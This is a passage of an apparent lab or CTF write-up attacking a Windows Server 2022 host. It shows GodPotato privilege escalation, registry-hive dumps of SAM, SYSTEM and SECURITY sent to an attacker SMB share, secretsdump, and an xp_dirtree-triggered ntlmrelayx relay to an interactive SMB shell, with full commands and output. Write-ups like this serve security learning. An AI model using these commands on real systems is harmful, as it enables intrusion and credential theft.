[+] [New Reverse Shell] => WIN-0MTGMLVOBBO 10.0.18.71 Microsoft_Windows_Server_2022_Standard_Evaluation-x64-based_PC 👤 nt authority\system 😍️ Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/akhilbangaru/.penelope/sessions/WIN-0MTGMLVOBBO~10.0.18.71-Microsoft_Windows_Server_2022_Standard_Evaluation-x64-based_PC/2026_12_23-16_36_37-771-nt authority\system.log

PS C:\Users\Public> whoami /all

USER INFORMATION
----------------

User Name           SID
=================== ========
nt authority\system S-1-5-18

GROUP INFORMATION
-----------------

Group Name                             Type             SID                                                           Attributes                              
====================================== ================ ============================================================= ==================================================
Mandatory Label\System Mandatory Level Label            S-1-16-16384                                                                                          
Everyone                               Well-known group S-1-1-0                                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545                                                  Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                   Well-known group S-1-5-6                                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11                                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15                                                      Mandatory group, Enabled by default, Enabled group
NT SERVICE\LSM                         Well-known group S-1-5-80-1230977110-1477712667-2747199032-477530733-939374687 Enabled by default, Enabled group, Group owner
LOCAL                                  Well-known group S-1-2-0                                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                 Alias            S-1-5-32-544                                                  Enabled by default, Enabled group, Group owner

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== ========
SeAssignPrimaryTokenPrivilege             Replace a process level token                                      Disabled
SeLockMemoryPrivilege                     Lock pages in memory                                               Enabled
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Disabled
SeTcbPrivilege                            Act as part of the operating system                                Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Disabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Disabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Disabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Disabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeCreatePermanentPrivilege                Create permanent shared objects                                    Enabled
SeBackupPrivilege                         Back up files and directories                                      Disabled
SeRestorePrivilege                        Restore files and directories                                      Disabled
SeShutdownPrivilege                       Shut down the system                                               Disabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeAuditPrivilege                          Generate security audits                                           Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Disabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeUndockPrivilege                         Remove computer from docking station                               Disabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Disabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled
```

* Idk why i was not able to save SAM , SYSTEM , SECURITY
* So i used the cmd option in `godpotato` to directly run the save cmd instead of getting a reverse shell

```
PS C:\Users\Public> ./GodPotato-NET4.exe -cmd "reg save HKLM\SAM \\10.200.134.6\share\SAM"
[*] CombaseModule: 0x140710561316864
[*] DispatchTable: 0x140710563907448
[*] UseProtseqFunction: 0x140710563199792
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\a0c19009-49e1-4db6-a7a1-ecd3d4752e1e\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000b002-0568-ffff-fb39-b9a3f4ffada2
[*] DCOM obj OXID: 0x57f9ade0cee90323
[*] DCOM obj OID: 0x9c7633860b07d55f
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 884 Token:0x848  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3272
The operation completed successfully.

PS C:\Users\Public> ./GodPotato-NET4.exe -cmd "reg save HKLM\SYSTEM \\10.200.134.6\share\SYSTEM"
[*] CombaseModule: 0x140710561316864
[*] DispatchTable: 0x140710563907448
[*] UseProtseqFunction: 0x140710563199792
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\2b6ac17a-d993-4158-b8a2-31facb0ac8c9\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00006002-137c-ffff-a7f7-927e8bbee657
[*] DCOM obj OXID: 0x52a3929f6f190587
[*] DCOM obj OID: 0x29a045173dd84f31
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 884 Token:0x848  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 2128
The operation completed successfully.

PS C:\Users\Public> ./GodPotato-NET4.exe -cmd "reg save HKLM\SECURITY \\10.200.134.6\share\SECURITY"
[*] CombaseModule: 0x140710561316864
[*] DispatchTable: 0x140710563907448
[*] UseProtseqFunction: 0x140710563199792
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\391a99f4-3aa3-488d-a901-a2fc29d2d632\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 00007c02-0ce4-ffff-be66-8a54021871ea
[*] DCOM obj OXID: 0x712f0c5d57114340
[*] DCOM obj OID: 0x57c3c2c228a2163d
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 884 Token:0x848  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 2004
The operation completed successfully.
```

![Local sam dump](<../.gitbook/assets/image 4 (8).png>)

Local sam dump

* I then ran local `secretsdump`
* Then using the local administrator hash i ran `secretsdump`

![secretsdump](<../.gitbook/assets/image 5 (8).png>)

* We can see clear text password of `sysadmin`

## Extra

* While enumerating the machine in `sysadmin` reverse shell i found cleartext credential for administrator

![ssh.lnk](<../.gitbook/assets/image 6 (6).png>)

![lnkparse on ssh.lnk](<../.gitbook/assets/image 7 (4).png>)

{% embed url="https://pypi.org/project/LnkParse3/" %}

* We also could use `xp_dirtree \\\attackser-ip\pwn` to get `ntlmrelayx shell` if the user we ran `xp_dirtree` has necessary permissions `ntlmrelayx` would dump `sam`

```
SQL (sa  dbo@master)> xp_dirtree \\10.200.134.6\pwn
subdirectory   depth   file
------------   -----   ----
```

```
impacket-ntlmrelayx -t 10.0.18.71 -i -smb2support
```

```
└─$ impacket-ntlmrelayx -t 10.0.18.71 -smb2support -i
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Protocol Client DCSYNC loaded..
[*] Protocol Client IMAPS loaded..
[*] Protocol Client IMAP loaded..
[*] Protocol Client RPC loaded..
[*] Protocol Client WINRMS loaded..
[*] Protocol Client MSSQL loaded..
[*] Protocol Client HTTP loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client SMTP loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client LDAP loaded..
[*] Protocol Client SMB loaded..
[*] Running in relay mode to single host
[*] Setting up SMB Server on port 445
[*] Setting up HTTP Server on port 80
[*] Setting up WCF Server on port 9389
[*] Setting up RAW Server on port 6666
[*] Setting up WinRM (HTTP) Server on port 5985
[*] Setting up WinRMS (HTTPS) Server on port 5986
[*] Setting up RPC Server on port 135
[*] Setting up MSSQL Server on port 1433
[*] Setting up RDP Server on port 3389
[*] Multirelay disabled

[*] Servers started, waiting for connections
[*] (SMB): Received connection from 10.0.18.71, attacking target smb://10.0.18.71
[*] (SMB): Authenticating connection from /@10.0.18.71 against smb://10.0.18.71 SUCCEED [1]
[*] smb:///@10.0.18.71 [1] -> Started interactive SMB client shell via TCP on 127.0.0.1:11000
```

```
nc 127.0.0.1 11000
```

```
└─$ nc 127.0.0.1 11000
Type help for list of commands
# help

 open {host,port=445} - opens a SMB connection against the target host/port
 reconnect - reconnect connection, useful for broken pipes & interrupted sessions
 login {domain/username,passwd} - logs into the current SMB connection, no parameters for NULL connection. If no password specified, it'll be prompted
 kerberos_login {domain/username,passwd} - logs into the current SMB connection using Kerberos. If no password specified, it'll be prompted. Use the DNS resolvable domain name
 login_hash {domain/username,lmhash:nthash} - logs into the current SMB connection using the password hashes
 logoff - logs off
 shares - list available shares
 use {sharename} - connect to an specific share
 cd {path} - changes the current directory to {path}
 lcd {path} - changes the current local directory to {path}
 pwd - shows current remote directory
 password - changes the user password, the new password will be prompted for input
 ls {wildcard} - lists all the files in the current directory
 lls {dirname} - lists all the files on the local filesystem.
 tree {filepath} - recursively lists all files in folder and sub folders
 rm {file} - removes the selected file
 mkdir {dirname} - creates the directory under the current path
 rmdir {dirname} - removes the directory under the current path
 put {filename} - uploads the filename into the current path
 get {filename} - downloads the filename from the current path
 mget {mask} - downloads all files from the current directory matching the provided mask
 rget {mask} - recursively downloads all files from the current directory and subdirectories matching the provided mask
 cat {filename} - reads the filename from the current path
 mount {target,path} - creates a mount point from {path} to {target} (admin required)
 umount {path} - removes the mount point at {path} without deleting the directory (admin required)
 list_snapshots {path} - lists the vss snapshots for the specified path
 info - returns NetrServerInfo main results
 who - returns the sessions currently connected at the target host (admin required)
 acl {filename,action,permissions,user/group} - displays or modifies file ACLs
 close - closes the current SMB Session
 exit - terminates the server process (and this session)

```

* For local sam dump we have to run `ntlmrelayx` without `-i`
* Since sysadmin is not local administrator we can’t dump sam

<figure><img src="../.gitbook/assets/image (22).png" alt=""><figcaption></figcaption></figure>
